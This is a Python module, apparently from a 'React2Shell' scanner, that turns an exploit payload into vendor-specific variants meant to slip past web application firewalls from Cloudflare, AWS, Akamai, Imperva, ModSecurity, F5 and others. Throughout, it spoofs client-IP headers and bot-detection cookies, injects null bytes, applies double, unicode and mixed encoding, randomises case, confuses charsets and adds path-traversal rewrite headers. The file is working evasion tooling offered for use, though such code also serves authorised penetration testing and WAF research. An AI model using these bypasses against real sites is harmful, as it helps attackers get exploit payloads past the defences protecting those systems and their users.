"""
Vendor-specific WAF bypass techniques for React2Shell scanner

Based on research from:
- https://github.com/0xInfection/Awesome-WAF
- https://waf-bypass.com/
- Team82/Claroty JSON-based SQL injection research
- Various security research papers and bug bounty reports

Each WAF vendor has specific weaknesses that can be exploited:
- Cloudflare: Unicode encoding, chunked transfer, header manipulation
- AWS WAF: JSON syntax parsing gaps, double URL encoding
- Akamai: Request fragmentation, bot detection bypasses
- Imperva: Mixed encoding, comment injection
- ModSecurity: SQL comment tricks, inline comments
- F5 BIG-IP: Parameter pollution, path normalization
- FortiWeb: Encoding combinations
- Barracuda: Case manipulation, null bytes
"""

import random
import string
import urllib.parse
from typing import Dict, Any, List, Optional, Tuple


class WAFBypassGenerator:
    """
    Generates vendor-specific WAF bypass payloads and headers.

    Usage:
        generator = WAFBypassGenerator()
        bypasses = generator.get_bypasses_for_waf('Cloudflare', original_payload)
    """

    def __init__(self):
        """Initialize bypass generator"""
        self._bypass_attempts = 0
        self._successful_bypasses: Dict[str, str] = {}  # waf_type -> technique

    def get_bypasses_for_waf(
        self,
        waf_type: str,
        payload_data: Dict[str, Any]
    ) -> List[Tuple[str, Dict[str, Any]]]:
        """
        Get vendor-specific bypass variants for a payload.

        Args:
            waf_type: Detected WAF type (e.g., 'Cloudflare', 'AWS WAF')
            payload_data: Original payload with 'headers' and 'body' keys

        Returns:
            List of (technique_name, modified_payload) tuples
        """
        waf_type_lower = waf_type.lower() if waf_type else ''
        bypasses = []

        # Get vendor-specific bypasses
        if 'cloudflare' in waf_type_lower:
            bypasses.extend(self._cloudflare_bypasses(payload_data))
        elif 'aws' in waf_type_lower or 'cloudfront' in waf_type_lower:
            bypasses.extend(self._aws_waf_bypasses(payload_data))
        elif 'akamai' in waf_type_lower:
            bypasses.extend(self._akamai_bypasses(payload_data))
        elif 'imperva' in waf_type_lower or 'incapsula' in waf_type_lower:
            bypasses.extend(self._imperva_bypasses(payload_data))
        elif 'modsecurity' in waf_type_lower:
            bypasses.extend(self._modsecurity_bypasses(payload_data))
        elif 'f5' in waf_type_lower or 'big-ip' in waf_type_lower or 'bigip' in waf_type_lower:
            bypasses.extend(self._f5_bypasses(payload_data))
        elif 'fortiweb' in waf_type_lower or 'fortinet' in waf_type_lower:
            bypasses.extend(self._fortiweb_bypasses(payload_data))
        elif 'barracuda' in waf_type_lower:
            bypasses.extend(self._barracuda_bypasses(payload_data))
        elif 'sucuri' in waf_type_lower:
            bypasses.extend(self._sucuri_bypasses(payload_data))
        elif 'google' in waf_type_lower or 'cloud armor' in waf_type_lower:
            bypasses.extend(self._google_cloud_armor_bypasses(payload_data))
        elif 'fastly' in waf_type_lower:
            bypasses.extend(self._fastly_bypasses(payload_data))
        elif 'citrix' in waf_type_lower or 'netscaler' in waf_type_lower:
            bypasses.extend(self._citrix_bypasses(payload_data))

        # Always add generic bypasses that work across multiple WAFs
        bypasses.extend(self._generic_bypasses(payload_data))

        return bypasses

    def _cloudflare_bypasses(self, payload_data: Dict[str, Any]) -> List[Tuple[str, Dict[str, Any]]]:
        """
        Cloudflare-specific bypass techniques.

        Cloudflare weaknesses:
        - Unicode normalization inconsistencies
        - Chunked transfer encoding
        - Origin IP exposure via DNS history
        - Header manipulation (X-Forwarded-For chains)
        """
        bypasses = []

        # 1. Unicode encoding bypass
        modified = self._apply_unicode_encoding(payload_data)
        bypasses.append(('cloudflare_unicode', modified))

        # 2. Header manipulation - add trusted proxy headers
        modified = self._copy_payload(payload_data)
        modified['headers']['X-Forwarded-For'] = '127.0.0.1'
        modified['headers']['X-Real-IP'] = '127.0.0.1'
        modified['headers']['X-Originating-IP'] = '127.0.0.1'
        bypasses.append(('cloudflare_trusted_proxy', modified))

        # 3. Add CF-Connecting-IP spoof attempt
        modified = self._copy_payload(payload_data)
        modified['headers']['CF-Connecting-IP'] = '127.0.0.1'
        modified['headers']['True-Client-IP'] = '127.0.0.1'
        bypasses.append(('cloudflare_ip_spoof', modified))

        # 4. Chunked encoding (split payload)
        modified = self._copy_payload(payload_data)
        modified['headers']['Transfer-Encoding'] = 'chunked'
        bypasses.append(('cloudflare_chunked', modified))

        # 5. Mixed case content-type
        modified = self._copy_payload(payload_data)
        if 'Content-Type' in modified['headers']:
            modified['headers']['Content-Type'] = modified['headers']['Content-Type'].replace(
                'multipart', 'MuLtIpArT'
            ).replace('form-data', 'FoRm-DaTa')
        bypasses.append(('cloudflare_case_mix', modified))

        return bypasses

    def _aws_waf_bypasses(self, payload_data: Dict[str, Any]) -> List[Tuple[str, Dict[str, Any]]]:
        """
        AWS WAF-specific bypass techniques.

        AWS WAF weaknesses (per Team82/Claroty research):
        - JSON syntax not fully supported in inspection
        - Double URL encoding
        - Unicode encoding gaps
        """
        bypasses = []

        # 1. Double URL encoding
        modified = self._apply_double_url_encoding(payload_data)
        bypasses.append(('aws_double_encode', modified))

        # 2. Unicode encoding
        modified = self._apply_unicode_encoding(payload_data)
        bypasses.append(('aws_unicode', modified))

        # 3. Add AWS-specific headers that might bypass inspection
        modified = self._copy_payload(payload_data)
        modified['headers']['X-Amz-Security-Token'] = 'bypass'
        modified['headers']['X-Forwarded-For'] = '10.0.0.1'  # Internal IP
        bypasses.append(('aws_internal_headers', modified))

        # 4. Content-Type variation
        modified = self._copy_payload(payload_data)
        if 'Content-Type' in modified['headers']:
            # Add charset that might confuse parser
            ct = modified['headers']['Content-Type']
            if 'charset' not in ct.lower():
                modified['headers']['Content-Type'] = f"{ct}; charset=utf-7"
        bypasses.append(('aws_charset_confusion', modified))

        return bypasses

    def _akamai_bypasses(self, payload_data: Dict[str, Any]) -> List[Tuple[str, Dict[str, Any]]]:
        """
        Akamai-specific bypass techniques.

        Akamai weaknesses:
        - Bot detection can be bypassed with proper headers
        - Request fragmentation
        - Cookie manipulation
        """
        bypasses = []

        # 1. Bot detection bypass - use realistic browser headers
        modified = self._copy_payload(payload_data)
        modified['headers']['User-Agent'] = (
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
            '(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
        )
        modified['headers']['Accept'] = 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'
        modified['headers']['Accept-Language'] = 'en-US,en;q=0.5'
        modified['headers']['Accept-Encoding'] = 'gzip, deflate, br'
        modified['headers']['DNT'] = '1'
        modified['headers']['Connection'] = 'keep-alive'
        modified['headers']['Upgrade-Insecure-Requests'] = '1'
        bypasses.append(('akamai_browser_spoof', modified))

        # 2. Add Akamai-specific cookies that might indicate trusted session
        modified = self._copy_payload(payload_data)
        modified['headers']['Cookie'] = '_abck=valid; bm_sv=valid; ak_bmsc=valid'
        bypasses.append(('akamai_cookie_spoof', modified))

        # 3. Origin header manipulation
        modified = self._copy_payload(payload_data)
        modified['headers']['X-Forwarded-For'] = '127.0.0.1, 10.0.0.1'
        modified['headers']['X-Real-IP'] = '127.0.0.1'
        bypasses.append(('akamai_origin_spoof', modified))

        return bypasses

    def _imperva_bypasses(self, payload_data: Dict[str, Any]) -> List[Tuple[str, Dict[str, Any]]]:
        """
        Imperva/Incapsula-specific bypass techniques.

        Imperva weaknesses:
        - Mixed encoding (hex + URL) bypasses
        - HTML entity encoding
        - Comment injection
        """
        bypasses = []

        # 1. Mixed encoding (hex + URL)
        modified = self._apply_mixed_encoding(payload_data)
        bypasses.append(('imperva_mixed_encode', modified))

        # 2. Unicode encoding
        modified = self._apply_unicode_encoding(payload_data)
        bypasses.append(('imperva_unicode', modified))

        # 3. Double URL encoding
        modified = self._apply_double_url_encoding(payload_data)
        bypasses.append(('imperva_double_encode', modified))

        # 4. Header manipulation
        modified = self._copy_payload(payload_data)
        modified['headers']['X-Forwarded-For'] = '127.0.0.1'
        modified['headers']['X-Originating-IP'] = '[127.0.0.1]'
        modified['headers']['X-Remote-IP'] = '127.0.0.1'
        bypasses.append(('imperva_header_spoof', modified))

        return bypasses

    def _modsecurity_bypasses(self, payload_data: Dict[str, Any]) -> List[Tuple[str, Dict[str, Any]]]:
        """
        ModSecurity-specific bypass techniques.

        ModSecurity weaknesses:
        - SQL comment tricks (/*!*/)
        - NUMBER.e notation bypass
        - Inline comments
        - Null byte injection
        - Transformation function gaps
        """
        bypasses = []

        # 1. Add inline SQL comments in body
        modified = self._copy_payload(payload_data)
        modified['body'] = modified['body'].replace(' ', '/**/')
        bypasses.append(('modsec_comment_space', modified))

        # 2. Null byte injection in path/params
        modified = self._copy_payload(payload_data)
        modified['body'] = modified['body'].replace('=', '%00=')
        bypasses.append(('modsec_null_byte', modified))

        # 3. Case randomization
        modified = self._apply_case_randomization(payload_data)
        bypasses.append(('modsec_case_random', modified))

        # 4. Unicode encoding
        modified = self._apply_unicode_encoding(payload_data)
        bypasses.append(('modsec_unicode', modified))

        # 5. Tab/newline injection
        modified = self._copy_payload(payload_data)
        modified['body'] = modified['body'].replace(' ', '\t')
        bypasses.append(('modsec_tab_space', modified))

        return bypasses

    def _f5_bypasses(self, payload_data: Dict[str, Any]) -> List[Tuple[str, Dict[str, Any]]]:
        """
        F5 BIG-IP ASM-specific bypass techniques.

        F5 weaknesses:
        - Parameter pollution
        - Path normalization issues
        - Encoding gaps
        """
        bypasses = []

        # 1. HTTP Parameter Pollution (HPP)
        modified = self._copy_payload(payload_data)
        # Duplicate parameters with different values
        if '=' in modified['body']:
            modified['body'] = modified['body'] + '&' + modified['body'].split('&')[0]
        bypasses.append(('f5_hpp', modified))

        # 2. Path normalization bypass
        modified = self._copy_payload(payload_data)
        modified['headers']['X-Original-URL'] = '/../../../'
        modified['headers']['X-Rewrite-URL'] = '/../../../'
        bypasses.append(('f5_path_normalize', modified))

        # 3. Unicode encoding
        modified = self._apply_unicode_encoding(payload_data)
        bypasses.append(('f5_unicode', modified))

        # 4. Double encoding
        modified = self._apply_double_url_encoding(payload_data)
        bypasses.append(('f5_double_encode', modified))

        return bypasses

    def _fortiweb_bypasses(self, payload_data: Dict[str, Any]) -> List[Tuple[str, Dict[str, Any]]]:
        """
        FortiWeb-specific bypass techniques.

        FortiWeb weaknesses:
        - Encoding combination bypasses
        - Header manipulation
        """
        bypasses = []

        # 1. Mixed encoding
        modified = self._apply_mixed_encoding(payload_data)
        bypasses.append(('fortiweb_mixed_encode', modified))

        # 2. Unicode encoding
        modified = self._apply_unicode_encoding(payload_data)
        bypasses.append(('fortiweb_unicode', modified))

        # 3. Header manipulation
        modified = self._copy_payload(payload_data)
        modified['headers']['X-Forwarded-For'] = '127.0.0.1'
        modified['headers']['X-Forwarded-Host'] = 'localhost'
        bypasses.append(('fortiweb_header_spoof', modified))

        return bypasses

    def _barracuda_bypasses(self, payload_data: Dict[str, Any]) -> List[Tuple[str, Dict[str, Any]]]:
        """
        Barracuda WAF-specific bypass techniques.

        Barracuda weaknesses:
        - Case manipulation
        - Null byte injection
        - Encoding bypasses
        """
        bypasses = []

        # 1. Case randomization
        modified = self._apply_case_randomization(payload_data)
        bypasses.append(('barracuda_case_random', modified))

        # 2. Null byte injection
        modified = self._copy_payload(payload_data)
        modified['body'] = '%00' + modified['body']
        bypasses.append(('barracuda_null_prefix', modified))

        # 3. Unicode encoding
        modified = self._apply_unicode_encoding(payload_data)
        bypasses.append(('barracuda_unicode', modified))

        return bypasses

    def _sucuri_bypasses(self, payload_data: Dict[str, Any]) -> List[Tuple[str, Dict[str, Any]]]:
        """
        Sucuri WAF-specific bypass techniques.
        """
        bypasses = []

        # 1. Unicode encoding
        modified = self._apply_unicode_encoding(payload_data)
        bypasses.append(('sucuri_unicode', modified))

        # 2. Double URL encoding
        modified = self._apply_double_url_encoding(payload_data)
        bypasses.append(('sucuri_double_encode', modified))

        # 3. Header manipulation
        modified = self._copy_payload(payload_data)
        modified['headers']['X-Forwarded-For'] = '127.0.0.1'
        modified['headers']['X-Sucuri-Clientip'] = '127.0.0.1'
        bypasses.append(('sucuri_header_spoof', modified))

        return bypasses

    def _google_cloud_armor_bypasses(self, payload_data: Dict[str, Any]) -> List[Tuple[str, Dict[str, Any]]]:
        """
        Google Cloud Armor-specific bypass techniques.
        """
        bypasses = []

        # 1. Unicode encoding
        modified = self._apply_unicode_encoding(payload_data)
        bypasses.append(('gcloud_unicode', modified))

        # 2. Internal IP header spoof
        modified = self._copy_payload(payload_data)
        modified['headers']['X-Forwarded-For'] = '10.0.0.1'
        modified['headers']['X-Cloud-Trace-Context'] = 'bypass'
        bypasses.append(('gcloud_internal_spoof', modified))

        return bypasses

    def _fastly_bypasses(self, payload_data: Dict[str, Any]) -> List[Tuple[str, Dict[str, Any]]]:
        """
        Fastly WAF-specific bypass techniques.
        """
        bypasses = []

        # 1. Unicode encoding
        modified = self._apply_unicode_encoding(payload_data)
        bypasses.append(('fastly_unicode', modified))

        # 2. Header manipulation
        modified = self._copy_payload(payload_data)
        modified['headers']['Fastly-Client-IP'] = '127.0.0.1'
        modified['headers']['X-Forwarded-For'] = '127.0.0.1'
        bypasses.append(('fastly_header_spoof', modified))

        return bypasses

    def _citrix_bypasses(self, payload_data: Dict[str, Any]) -> List[Tuple[str, Dict[str, Any]]]:
        """
        Citrix NetScaler-specific bypass techniques.
        """
        bypasses = []

        # 1. Unicode encoding
        modified = self._apply_unicode_encoding(payload_data)
        bypasses.append(('citrix_unicode', modified))

        # 2. Header manipulation
        modified = self._copy_payload(payload_data)
        modified['headers']['X-Forwarded-For'] = '127.0.0.1'
        modified['headers']['NS-CLIENT-IP'] = '127.0.0.1'
        bypasses.append(('citrix_header_spoof', modified))

        return bypasses

    def _generic_bypasses(self, payload_data: Dict[str, Any]) -> List[Tuple[str, Dict[str, Any]]]:
        """
        Generic bypass techniques that work across multiple WAF vendors.
        """
        bypasses = []

        # 1. HTTP Method override
        modified = self._copy_payload(payload_data)
        modified['headers']['X-HTTP-Method-Override'] = 'POST'
        modified['headers']['X-Method-Override'] = 'POST'
        bypasses.append(('generic_method_override', modified))

        # 2. Content-Type variations
        content_types = [
            'application/x-www-form-urlencoded',
            'text/plain',
            'application/json',
            'text/xml',
        ]
        for ct in content_types:
            modified = self._copy_payload(payload_data)
            modified['headers']['Content-Type'] = ct
            bypasses.append((f'generic_ct_{ct.split("/")[-1]}', modified))

        # 3. Accept header variation
        modified = self._copy_payload(payload_data)
        modified['headers']['Accept'] = '*/*'
        modified['headers']['Accept-Encoding'] = 'identity'
        bypasses.append(('generic_accept_all', modified))

        return bypasses

    # === Encoding Helper Methods ===

    def _copy_payload(self, payload_data: Dict[str, Any]) -> Dict[str, Any]:
        """Create a deep copy of payload data"""
        return {
            'headers': payload_data['headers'].copy(),
            'body': payload_data['body'],
            'boundary': payload_data.get('boundary')
        }

    def _apply_unicode_encoding(self, payload_data: Dict[str, Any]) -> Dict[str, Any]:
        """Apply Unicode (%uXXXX) encoding to payload body"""
        modified = self._copy_payload(payload_data)
        # Encode specific characters that might trigger WAF
        body = modified['body']

        # Common characters to encode in Unicode format
        replacements = [
            ('=', '%u003d'),
            ("'", '%u0027'),
            ('"', '%u0022'),
            ('<', '%u003c'),
            ('>', '%u003e'),
            ('(', '%u0028'),
            (')', '%u0029'),
        ]

        for char, encoded in replacements:
            if char in body:
                # Only encode some occurrences to avoid breaking payload
                body = body.replace(char, encoded, 1)

        modified['body'] = body
        return modified

    def _apply_double_url_encoding(self, payload_data: Dict[str, Any]) -> Dict[str, Any]:
        """Apply double URL encoding to payload body"""
        modified = self._copy_payload(payload_data)
        body = modified['body']

        # Double encode special characters
        # First encoding: char -> %XX
        # Second encoding: % -> %25
        replacements = [
            ('=', '%253d'),  # = -> %3d -> %253d
            ("'", '%2527'),  # ' -> %27 -> %2527
            ('"', '%2522'),  # " -> %22 -> %2522
            (' ', '%2520'),  # space -> %20 -> %2520
        ]

        for char, encoded in replacements:
            if char in body:
                body = body.replace(char, encoded, 1)

        modified['body'] = body
        return modified

    def _apply_mixed_encoding(self, payload_data: Dict[str, Any]) -> Dict[str, Any]:
        """Apply mixed hex and URL encoding"""
        modified = self._copy_payload(payload_data)
        body = modified['body']

        # Mix of URL encoding and hex encoding
        replacements = [
            ('=', '\\x3d'),
            ("'", '\\x27'),
            ('"', '\\x22'),
            ('<', '&lt;'),
            ('>', '&gt;'),
        ]

        for char, encoded in replacements:
            if char in body:
                body = body.replace(char, encoded, 1)

        modified['body'] = body
        return modified

    def _apply_case_randomization(self, payload_data: Dict[str, Any]) -> Dict[str, Any]:
        """Apply random case to alphabetic characters"""
        modified = self._copy_payload(payload_data)
        body = modified['body']

        # Randomize case of some letters
        result = []
        for char in body:
            if char.isalpha() and random.random() > 0.5:
                char = char.swapcase()
            result.append(char)

        modified['body'] = ''.join(result)
        return modified

    def get_stats(self) -> Dict[str, Any]:
        """Get bypass attempt statistics"""
        return {
            'bypass_attempts': self._bypass_attempts,
            'successful_bypasses': dict(self._successful_bypasses)
        }

    def record_success(self, waf_type: str, technique: str):
        """Record a successful bypass technique"""
        self._successful_bypasses[waf_type] = technique


# Convenience function for quick access
def get_waf_bypasses(waf_type: str, payload_data: Dict[str, Any]) -> List[Tuple[str, Dict[str, Any]]]:
    """
    Get vendor-specific WAF bypass variants for a payload.

    Args:
        waf_type: Detected WAF type
        payload_data: Original payload

    Returns:
        List of (technique_name, modified_payload) tuples
    """
    generator = WAFBypassGenerator()
    return generator.get_bypasses_for_waf(waf_type, payload_data)
